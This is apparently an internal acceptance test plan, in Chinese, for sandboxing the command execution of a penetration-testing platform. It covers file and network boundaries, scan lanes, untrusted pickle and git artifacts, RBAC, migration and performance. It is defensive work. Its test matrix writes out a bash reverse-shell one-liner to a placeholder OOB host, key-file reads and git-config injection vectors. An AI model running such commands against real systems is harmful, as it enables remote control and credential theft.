# KAIYANG Linux 全功能沙箱验收

> 状态：脚本与文档已就绪，**尚未在测试机执行**（`192.168.127.125` 不可达，见 §11）。
> 日期：2026-12-04　分支：`feat/sandbox-test`
> 关联方案：[`docs/security/artexpot-countermeasure-plan.md`](../security/artexpot-countermeasure-plan.md)
> 验收目标：证明沙箱改造后，“目标侧 artifact → 本机代码执行 → 读密钥/出网/持久化”四段链路被切断，
> 同时 nmap/sqlmap/nuclei/ffuf/浏览器、OOB、反向 shell、内网、反序列化分析等能力不降级。

---

## 0. 结论先行

1. 当前仓库只有加固方案，**没有已合入的沙箱执行器**。因此验收脚本按“可插拔执行器 + bwrap 策略模拟”设计：
   - 正式验收必须用 `--sandbox-exec` 指向产品执行器；
   - 未接执行器时 `lane=bwrap`，只验证目标策略本身和主机前提，**不能替代产品验收**。
2. 现有 systemd 单元有两个与沙箱直接冲突的点，实施前必须处理：
   - `RestrictNamespaces=true`：服务内无法创建 user/mount/pid 等 namespace；
   - `ReadWritePaths=/opt/kaiyang`：任务目录可写的同时，整个安装目录也可写，需收窄到 `data/` 与任务目录。
3. 纯扫描（nmap SYN / masscan）是否走 host lane，**必须由产品输出可观测标记**（结构化日志/任务事件）。
   没有标记时脚本只能记 SKIP，不能凭“扫描成功”推断 lane。
4. 测试机 `192.168.127.125` 的 ICMP、22、8787 全部超时；同网段 `192.168.127.135:22` 正常，
   判断为主机离线或未开机，而非网段不通。当前验收状态：**BLOCKED**。

---

## 1. 范围与非目标

### 1.1 范围

- Intel/AMD64 与 ARM64 的 Ubuntu 22.04 / 24.04 裸机或 Docker 部署。
- 沙箱执行域：基础命令、文件边界、网络边界、扫描 lane、artifact 处理、git、报告、更新、RBAC。
- `off / warn / enforce` 三档行为与迁移、回滚、性能对比。

### 1.2 非目标

- 不修改业务代码；本分支只交付脚本与文档。
- 不评估蜜罐/靶场本身的实现，不回注、不攻击靶场运营方。
- 不把“提示词里写了禁止”当作隔离证据；只认工具层/内核层强制。
- 不追求“零性能开销”；只要求能力等价、开销可度量且可接受。

---

## 2. 安全红线（执行前必读）

1. **不得在测试机执行真实 mhtshop/ArtexPot payload**，除非同时满足：
   - 测试机位于**隔离网段**（无公网出口、无生产资产可达）；
   - 对 payload 只做**只读分析**（`pickletools.genops`、字符串/哈希/格式检查），不 `pickle.load`、不 import `.pyc`、
     不运行官方 viewer/`health.sh`/`git clone` 恶意仓库。
2. 所有“恶意样本”一律用**惰性 marker** 替代：只写固定字符串到任务目录，不含网络、持久化、提权逻辑。
3. 禁止在宿主直接打开测试产物：`.pkl`、`.pyc`、`.db`、`.git/config`、目标提供的脚本/二进制。
4. 反向 shell、OOB 只连**本次实验自己的监听器**；监听器绑定实验网段地址，结束后立即关闭。
5. 证据中的 token、cookie、密钥、密码一律脱敏；`jwt.key`/`vault.key` 只记录“可读/拒绝”，不记录内容。
6. 任一逃逸用例成功后，测试机按已失陷处理：保留快照，重建后再继续。

---

## 3. 环境与前提

| 项 | 要求 | 检查命令 / 判据 |
|---|---|---|
| 发行版 | Ubuntu 22.04/24.04，x86_64/arm64 | `source /etc/os-release; echo $PRETTY_NAME` |
| 内核 | unprivileged user namespace 可用 | `unshare -Ur true`；`sysctl kernel.unprivileged_userns_clone` |
| AppArmor | 24.04 默认限制 userns | `sysctl kernel.apparmor_restrict_unprivileged_userns` |
| bubblewrap | `bwrap --version`；建议 ≥ 0.8 | `bwrap --unshare-user --ro-bind / / -- /bin/true` |
| KAIYANG | 安装目录 `/opt/kaiyang`；服务用户 `kaiyang` | `systemctl show kaiyang -p User` |
| 任务目录 | `/opt/kaiyang/data/tasks`，服务用户可写 | `sudo -u kaiyang test -w /opt/kaiyang/data/tasks` |
| API | `:8787`，`/api/health` 返回 200 | `curl -k -sS http://127.0.0.1:8787/api/health` |
| hostd | `/run/kaiyang/hostd.sock` 存在 | 沙箱内必须不可见 |
| 工具链 | nmap、masscan、sqlmap、nuclei、ffuf、chromium、python3、git | `command -v` + 版本 |
| 网络 | 隔离实验网段 + 一个自建监听器 | 不接公网、不指向生产 |

### 3.1 现有 systemd 单元（必须核对）

`install.sh` 生成的 `kaiyang.service` 当前包含：

```ini
RestrictNamespaces=true
ProtectSystem=strict
ReadWritePaths=/opt/kaiyang
ProtectHome=true
NoNewPrivileges=true
CapabilityBoundingSet=CAP_NET_RAW CAP_NET_ADMIN CAP_NET_BIND_SERVICE
AmbientCapabilities=CAP_NET_RAW CAP_NET_ADMIN CAP_NET_BIND_SERVICE
```

验收判据：

- `RestrictNamespaces=true` 时，服务子进程无法 `unshare(CLONE_NEWUSER|...)`，bwrap 必然失败。
  应改为**独立沙箱 unit**，或按最小集合允许 `user mount pid ipc uts cgroup`。
- `ReadWritePaths=/opt/kaiyang` 让 `/opt/kaiyang` 整树可写；沙箱若共享该 mount namespace，仍可改二进制/skills。
  应收窄为 `data/`、任务目录、`tmp/`；`/app` 或安装目录主体只读。
- host lane 若与不可信 artifact 共用同一进程，`CAP_NET_RAW` 会同时暴露给 artifact；建议把 raw 扫描放进独立 host-lane 服务。

---

## 4. `off / warn / enforce` 三档

> 具体配置键以实现为准。脚本用 `--mode` 仅标注元数据；行为由执行通道（lane）决定。
> 建议实现：环境变量 `KAIYANG_SANDBOX_MODE=off|warn|enforce`，并写入设置页 `sandbox_mode`，重启生效。

| 维度 | `off` | `warn` | `enforce` |
|---|---|---|---|
| 命令执行位置 | 宿主直跑（现状） | 优先沙箱；沙箱不可用时退回宿主 | 沙箱不可用即拒绝执行 |
| 越界行为（读密钥/写 `/app`） | 允许，仅记录 would-block | 允许但告警 + 任务事件 | 硬拒绝（ENOENT/EACCES/EROFS） |
| 纯扫描 lane | host | host 或沙箱，记录实际 lane | 必须明确 lane；raw 扫描走 host lane |
| git/artifact | 不干预 | 告警并继续 | 工具层拒绝危险解析/执行 |
| 失败策略 | fail-open | fail-open + 告警 | **fail-closed** |
| 适用场景 | 基线、紧急回滚 | 灰度、兼容性观察 | 生产默认 |

### 4.1 三档验证方法

对每个档位跑同一组用例，记录差异：

```bash
# off 基线：直接跑，不接执行器
scripts/sandbox-e2e.sh --lane direct --baseline --mode off --keep

# warn/enforce：接产品执行器
scripts/sandbox-e2e.sh --sandbox-exec /usr/local/bin/kaiyang-sandbox-exec \
  --mode warn --keep --require-lane-log
scripts/sandbox-e2e.sh --sandbox-exec /usr/local/bin/kaiyang-sandbox-exec \
  --mode enforce --keep --require-lane-log
```

期望差异：

| 用例 | off | warn | enforce |
|---|---|---|---|
| 沙箱内读 `jwt.key` | 可读 | 可读 + 告警（或已拒绝 + 告警） | 拒绝 |
| 写 `/app` | 可写 | 可写 + 告警（或拒绝 + 告警） | 拒绝 |
| 沙箱执行器缺失 | 不适用 | 退回宿主 + 告警 | 任务失败 |
| 纯扫描 lane 标记 | 无（host 直跑） | 有，允许 host/sandbox | 有，必须可解释 |
| 任务成功率 | 基线 | 与基线差 ≤ 2% | 与基线差 ≤ 2% |

---

## 5. 测试矩阵

> 所有命令都在**隔离实验网段**执行；`<LAB>` 为实验宿主，`<PORT>` 为临时监听端口。
> “证据”列要求保存原始命令、退出码、关键输出/截图、任务 ID、时间戳。

### 5.1 基础命令与文件边界

| ID | 用例 | 操作 | enforce 期望 | 证据 |
|---|---|---|---|---|
| S-01 | 身份与 cwd | 沙箱内 `id; pwd` | 返回非宿主服务用户语义的沙箱身份；cwd=任务目录（或映射目录） | 原始输出 |
| S-02 | `/app` 不可见 | `ls -A /app` | 不存在 / 空 / 拒绝 | 退出码 + 输出 |
| S-03 | 平台密钥不可读 | `cat /opt/kaiyang/jwt.key`、`vault.key`、`config.json` | 拒绝或不存在；**绝不输出内容** | 退出码 |
| S-04 | `/etc/passwd` 可见 | `head -1 /etc/passwd` | 可读 | 首行（脱敏） |
| S-05 | 任务目录可写 | `touch <task>/e2e` | 成功 | 文件存在 |
| S-06 | `/app` 不可写 | `touch /app/e2e` | 失败（EROFS/ENOENT/EACCES） | 退出码 |
| S-07 | 安装目录不可写 | `touch /opt/kaiyang/e2e` | 失败 | 退出码 |
| S-08 | hostd socket 不可见 | `ls -l /run/kaiyang/hostd.sock` | 不存在/拒绝 | 退出码 |
| S-09 | 环境变量 allowlist | `env` | 无 `ARTEX_*`/`KAIYANG_*`/`POJUN_*`/`CANARY`/云密钥 | env 脱敏列表 |
| S-10 | 持久化路径 | `touch ~/.bashrc`、`~/.claude.json` | 只写沙箱内临时 HOME；宿主不变 | 宿主文件 mtime/hash |

自动化：`scripts/sandbox-e2e.sh` 覆盖 S-01～S-07、git、网络、扫描 lane。

### 5.2 工具链

| ID | 工具 | 操作 | 期望 | 备注 |
|---|---|---|---|---|
| T-01 | nmap connect | `nmap -Pn -sT -p<PORT> <LAB>` | 成功，端口 open | 网络保留 |
| T-02 | nmap SYN | `nmap -Pn -sS -p<PORT> <LAB>` | 由 host lane 承接并成功；或明确拒绝并提示 lane | 需 lane 标记 |
| T-03 | masscan | `masscan -p<PORT> <LAB> --rate 1000` | 同 T-02 | raw socket / PF_PACKET |
| T-04 | sqlmap | 对本地 mock HTTP：`sqlmap -u 'http://<LAB>:<PORT>/?id=1' --batch --level=1 --risk=1` | 正常完成扫描与输出 | 不指向真实目标 |
| T-05 | nuclei | `nuclei -u http://<LAB>:<PORT> -t <本地模板> -silent` | 正常加载模板/发请求/输出 | 模板目录只读 |
| T-06 | ffuf | `ffuf -u http://<LAB>:<PORT>/FUZZ -w <本地小字典>` | 正常完成 | 字典可读 |
| T-07 | 浏览器 | KAIYANG 浏览器工具或 `chromium --headless=new --no-sandbox --dump-dom http://<LAB>:<PORT>/` | 成功渲染；无宿主 profile/cookie | 需 `/dev/shm`、可写 HOME/tmp |
| T-08 | curl/代理 | `curl -x <recorder> http://<LAB>:<PORT>/`、`curl --noproxy '*'` | 代理链路可用；直连策略符合任务 scope | 记录出口 IP |

工具链验收重点不是“能跑”，而是：**扫描结果与 off 档一致、lane 可解释、无宿主密钥/持久化副作用**。

### 5.3 网络、OOB、反向 shell、内网

| ID | 用例 | 操作 | 期望 |
|---|---|---|---|
| N-01 | 出站到目标 | 沙箱内 `curl http://<LAB>:<PORT>/` | 成功（网络保留），源地址/NAT 符合设计 |
| N-02 | OOB 回连 | 沙箱内 `curl http://<OOB>:<PORT>/<taskid>` | 监听器收到请求；不泄露平台 env/密钥 |
| N-03 | 反向 shell | 沙箱内 `bash -c 'bash -i >& /dev/tcp/<OOB>/<PORT> 0>&1'` | 仅连到实验监听器；可获得 shell；宿主无残留进程 |
| N-04 | 内网横向 | 从沙箱访问实验内网另一台主机端口 | 可达性与 off 档一致；无默认全禁 |
| N-05 | DNS/代理 | `getent hosts <LAB>`；经代理访问 | 解析/代理符合配置 |
| N-06 | 越界出网（可选） | 访问实验网段外的 sink | 记录/告警/阻断按模式；不得静默成功且无日志 |

反向 shell 只验证“能力保留”，不验证持久化；命令、监听器、目标全部使用实验地址。

### 5.4 不可信 artifact（pickle / pyc / 供应链）

> 所有样本为惰性 marker；禁止真实 mhtshop/ArtexPot payload。

| ID | 载体 | 操作 | 期望 |
|---|---|---|---|
| A-01 | pickle 静态 | 用 `pickletools.genops` / 白名单 Unpickler 检查 | 平台工具不执行；无子进程、无 marker |
| A-02 | pickle 执行隔离 | 在沙箱内显式 `pickle.load` 惰性 marker | 仅任务目录出现 marker；宿主无写入、无出网 |
| A-03 | `.pyc` | 放置 hash-based/普通 pyc；工具只做 magic/hash 对比 | 不 import、不执行；`__pycache__` 不进入工作区 |
| A-04 | 标准库影子 | artifact 目录放 `json.py`/`base64.py`/`hashlib.py`（写 marker） | 平台工具不 `sys.path.insert`；无 marker |
| A-05 | GDBM/celery/shelve | `dbm` 打开、zlib 解压看头 | 只做格式检查；不 unpickle 内层 |
| A-06 | 压缩包 | zip/tar 解包到任务目录 | 路径遍历被拦；不自动执行 |
| A-07 | native helper | 只读 `file`/`readelf`/哈希 | 不运行目标提供的 helper/SDK |
| A-08 | pip 供应链 | 目标私有 index 包 | 平台不自动 `pip install`；沙箱内安装也不得读密钥/出网 |

判定：A-01/A-03/A-04/A-05 出现 marker 或子进程即 **FAIL**；A-02 只允许 marker 落在任务目录，宿主 `/opt/kaiyang`、`~/.claude.json`、`~/.cursor` 不得变化。

### 5.5 git hook / fsmonitor

| ID | 用例 | 操作 | 期望 |
|---|---|---|---|
| G-01 | clone 可疑仓库 | 本地假 repo（`core.fsmonitor` 指向惰性 marker）→ 沙箱内 `git clone` + `git status` | marker 不出现；clone 内无 `core.fsmonitor` |
| G-02 | 重建 `.git` | `cp -a` 假 repo 为 `reconstructed`，沙箱内 `git status` | 若产品承诺 sanitizer：marker 不出现；否则至少限定在沙箱内并告警 |
| G-03 | hooksPath | repo/global `core.hooksPath` 指向 marker | 不执行；沙箱 HOME 隔离、`GIT_CONFIG_NOSYSTEM=1` |
| G-04 | `.git/config` 注入 | `fsmonitor`、`insteadOf`、`sshCommand` | 不执行外部命令；不读取宿主 SSH 凭据 |
| G-05 | 宿主 git 配置 | `git config --global --list` | 沙箱内为空/临时 HOME，无宿主 `~/.gitconfig` |

说明：`git clone` 本身不会复制源仓库的 `.git/config`，所以 G-01 是回归项；真正有判别力的是 G-02
（模拟 git-dumper 重建的 `.git`）。两者都要记录，不得只跑 G-01 就宣称安全。

### 5.6 报告、更新、RBAC

| ID | 用例 | 操作 | 期望 |
|---|---|---|---|
| R-01 | 报告生成 | 完成一个含 finding 的任务 → `POST /api/reports/generate` → 轮询 → `GET /api/reports/{id}/download` | 生成 docx 可打开、内容含任务/finding；文件不落到沙箱可写区 |
| R-02 | 报告模板 | 修改模板/上传 logo | 仅管理员；沙箱内不可改 `/opt/kaiyang/report` |
| R-03 | 更新检查 | `GET /api/update/check` | 正常返回版本/通道；不需要沙箱 |
| R-04 | 更新/回滚 | `POST /api/update/apply` → 重启 → `POST /api/update/rollback` | 维护窗口内执行；回滚后二进制/版本恢复；`sandbox_mode` 保持 |
| R-05 | RBAC 只读 | admin 建 operator/viewer；viewer `GET /api/tasks` | 200；viewer `POST /api/tasks` / 批量控制 / 审计 = 403 |
| R-06 | RBAC 运维 | operator 读审计/日志、建任务 | 200/允许；`/api/rbac/users` = 403 |
| R-07 | RBAC 沙箱配置 | operator/viewer 修改 `sandbox_mode`/hostd 安装 | 403；admin 允许；审计留痕 |
| R-08 | 审计 | 越权与沙箱拒绝事件 | `/api/audit/logs` 可检索；含任务 ID、命令、lane、决策 |

RBAC 基线参考 `server/rbac_e2e_test.go`；新增的沙箱相关路由必须补 `permissionForRequest` 映射，否则默认 admin-only。

### 5.7 生命周期、并发、故障

| ID | 用例 | 操作 | 期望 |
|---|---|---|---|
| L-01 | 任务目录持久 | 任务中断/恢复 | 工作区保留；沙箱重建后仍可读写 |
| L-02 | 沙箱销毁 | 任务结束/超时/取消 | 沙箱进程/临时 mount 清理；无孤儿进程 |
| L-03 | 长任务/后台 job | 启动 >10 分钟扫描 | 不被沙箱生命周期误杀；日志/产物完整 |
| L-04 | 并发 | 4～8 个任务同时跑 | 无 lane 串扰/密钥串读；性能在阈值内 |
| L-05 | 服务重启 | `systemctl restart kaiyang` | 运行中任务按策略恢复/失败可解释；沙箱状态不残留 |
| L-06 | 执行器崩溃 | kill sandbox helper | enforce 下任务失败并告警；不得退回宿主静默执行 |

---

## 6. 迁移步骤

### 6.1 准备与备份

```bash
sudo systemctl stop kaiyang
sudo tar czf /root/kaiyang-backup-$(date +%F).tgz /opt/kaiyang /etc/systemd/system/kaiyang*.service
pg_dump -U kaiyang kaiyang > /root/kaiyang-$(date +%F).sql
```

### 6.2 安装与功能探测

```bash
sudo apt-get update && sudo apt-get install -y bubblewrap
bwrap --version
unshare -Ur true
scripts/sandbox-e2e.sh --install-bwrap   # 仅测试机，显式允许时
```

Ubuntu 24.04：

- `kernel.apparmor_restrict_unprivileged_userns=1` 时，优先为沙箱二进制安装 AppArmor profile；
- 临时验证可 `sysctl -w kernel.apparmor_restrict_unprivileged_userns=0`，但必须评估后持久化，不由脚本自动改。

### 6.3 systemd 调整（按实现二选一）

1. **独立沙箱 unit（推荐）**：`kaiyang-sandbox.service` 单独允许所需 namespace，主服务保持 `RestrictNamespaces=true`；
2. **主服务精确放开**：把 `RestrictNamespaces=true` 改为仅允许 `user mount pid ipc uts cgroup` 的列表，
   同时把 `ReadWritePaths` 收窄到 `data/`、任务目录、`tmp/`。

无论哪种，都要保证：

- `/app` 或 `/opt/kaiyang` 主体只读；
- 密钥不在沙箱 mount namespace 内；
- host lane 的 raw socket 能力不暴露给 artifact 沙箱。

### 6.4 灰度顺序

1. 备份 + 安装 bwrap + 跑 `--lane bwrap` 自检；
2. 接入执行器，`--mode off` 记录基线（成功率、耗时、工具覆盖）；
3. 切 `warn`，跑 24h / ≥10 个任务，收集越界告警与 lane 日志；
4. 修完 P0/P1 问题后切 `enforce`，重跑完整矩阵；
5. 观察 72h，确认任务成功率下降 ≤2%、性能在阈值内，再全量。

### 6.5 回滚

| 级别 | 操作 | 验证 |
|---|---|---|
| 快速 | `KAIYANG_SANDBOX_MODE=off`（或设置页）→ `systemctl restart kaiyang` | `sandbox-e2e.sh --lane direct --baseline` 全 PASS |
| 服务级 | 停用/回退沙箱 unit，恢复主服务原 unit drop-in | `systemctl cat kaiyang` 与备份一致 |
| 完整 | 恢复 `/opt/kaiyang` 备份 + systemd 单元 + DB dump | 版本、任务、报告、RBAC 与迁移前一致 |
| 紧急 | 保留 bwrap 不卸载（无副作用）；关闭模式即可；必要时回退二进制 | health、任务创建、扫描各跑一条 |

回滚触发条件：任务成功率下降 >5%、扫描能力明显降级、报告/更新失败、发现任何宿主密钥可读或持久化写入。

---

## 7. 性能对比

### 7.1 方法

```bash
# 关闭并发任务，固定 CPU governor/频率，预热缓存
scripts/sandbox-bench.sh --runs 10 --warmup 2 --mode both \
  --sandbox-exec /usr/local/bin/kaiyang-sandbox-exec \
  --max-overhead-pct 30 --max-startup-ms 800
```

- 10 个短命令：`true`、`id`、`pwd`、`printf`、`ls /tmp`、`head /etc/passwd`、`uname`、`date`、
  `python3 -c pass`、一次任务目录写入/删除。
- 每命令 `runs` 次，取成功样本算术平均；预热样本剔除。
- 启动延迟单独测一次 `true`（含执行器/bwrap 启动）。

### 7.2 记录表

| 指标 | off | enforce | 增量 | 阈值 |
|---|---|---|---|---|
| 短命令平均耗时 | ____ ms | ____ ms | ____ % | ≤30% 或 ≤300ms 绝对值 |
| 启动延迟（冷） | ____ ms | ____ ms | +____ ms | ≤800ms（预热池目标 ≤200ms） |
| 任务总耗时（扫描型） | ____ s | ____ s | ____ % | ≤15% |
| 任务成功率 | ____ % | ____ % | ____ pp | 下降 ≤2pp |
| 峰值内存/任务 | ____ MB | ____ MB | ____ % | 记录，不设硬阈值 |

> 性能是“功能等价”的代价，不是阻断项；但超过阈值必须解释并给出预热池/镜像优化方案。

---

## 8. 证据与判定

每条用例必须落到三态之一：

- **PASS（证实）**：原始命令 + 退出码 + 关键输出/截图 + 任务 ID + 时间戳；可复现。
- **FAIL（证实失败）**：同上，且指出实际行为与期望的差异。
- **BLOCKED（阻塞）**：主机不可达、执行器未实现、缺少 lane 标记等；记录已试命令与阻塞点，不得伪造 PASS。

证据保存建议：

```
evidence/sandbox-<date>/
  e2e.log                 # sandbox-e2e.sh 完整输出（--keep 保留任务目录）
  bench.txt               # sandbox-bench.sh 输出
  task-<id>/              # 任务产物、marker、报告
  journal-kaiyang.log     # journalctl -u kaiyang --since ...
  requests/*.http         # 关键 API 原始请求/响应
```

敏感信息处理：密钥/token 只记“可读/拒绝”；API 请求头中的 `Authorization`、Cookie 打码。

---

## 9. 自动化脚本

### 9.1 `scripts/sandbox-e2e.sh`

覆盖：Ubuntu/userns/bwrap 前提、安装提示（默认不装）、`/opt/kaiyang` 与任务目录、服务/端口、
基础隔离、网络保留、nmap/masscan、git clone/fsmonitor。

```bash
# 生产执行器（正式验收）
scripts/sandbox-e2e.sh --sandbox-exec /usr/local/bin/kaiyang-sandbox-exec \
  --mode enforce --require-lane-log --keep

# 仅 bwrap 策略自检
sudo -u kaiyang scripts/sandbox-e2e.sh --lane bwrap --mode enforce --keep

# off 基线
scripts/sandbox-e2e.sh --lane direct --baseline --mode off --keep
```

退出码：`0` 无 FAIL；`1` 有 FAIL；`2` 参数/环境错误。`WARN` 默认不阻断，`--strict` 计为 FAIL。

执行器契约：

```
<exec> --task-dir <TASK_DIR> -- /bin/sh <script> [args...]
```

脚本会把探针写在任务目录内，再交给执行器运行；stdout/stderr/退出码原样返回。

局限：

- 未接执行器时 `lane=bwrap` 是**策略模拟**，不是产品实现；
- 无法仅凭扫描成功判断 lane，必须 `--lane-log` 或 journald 中有 host lane 标记；
- 浏览器、sqlmap/nuclei/ffuf、报告、更新、RBAC 需按 §5 手工/API 验收。

### 9.2 `scripts/sandbox-bench.sh`

```bash
scripts/sandbox-bench.sh --runs 10 --warmup 2 --mode both \
  --sandbox-exec /usr/local/bin/kaiyang-sandbox-exec
```

输出 off/enforce 的平均耗时、启动延迟、开销百分比；可用 `--max-overhead-pct`、`--max-startup-ms` 设阈值。

---

## 10. 建议执行顺序（单机 1 天版）

1. 主机前提 + bwrap 自检（15 min）；
2. `lane=direct --baseline` 记录 off 指标（30 min）；
3. 接入执行器，`mode=warn` 跑 e2e + 手工工具链（2 h）；
4. `mode=enforce` 重跑；补 OOB/反向 shell/内网/artifact/git（3 h）；
5. 报告/更新/RBAC（1.5 h）；
6. 性能对比 + 证据整理（1 h）。

---

## 11. 当前状态与阻塞

| 项 | 状态 | 说明 |
|---|---|---|
| `192.168.127.125` SSH/API/ICMP | **BLOCKED** | 端口 22/8787 连接超时、ping 100% 丢失；`.135:22` 正常，判断主机离线 |
| 沙箱执行器 CLI | 待确认 | 仓库当前无实现；脚本按 `--sandbox-exec` 契约预留 |
| `sandbox_mode` 配置键 | 待确认 | 文档建议 `KAIYANG_SANDBOX_MODE`/设置页 `sandbox_mode` |
| host lane 标记格式 | 待确认 | 需结构化事件（如 `event=sandbox_lane lane=host tool=nmap task=<id>`） |
| systemd namespace 放开方式 | 待决策 | 独立 unit vs 精确 allowlist |
| Ubuntu 24.04 AppArmor userns | 待验证 | 需测试机实测 bwrap；脚本会给出现场诊断 |

> 阻塞解除后，按 §10 执行，并把每一项更新为 PASS/FAIL/BLOCKED；不得用“疑似”“应该”代替证据。
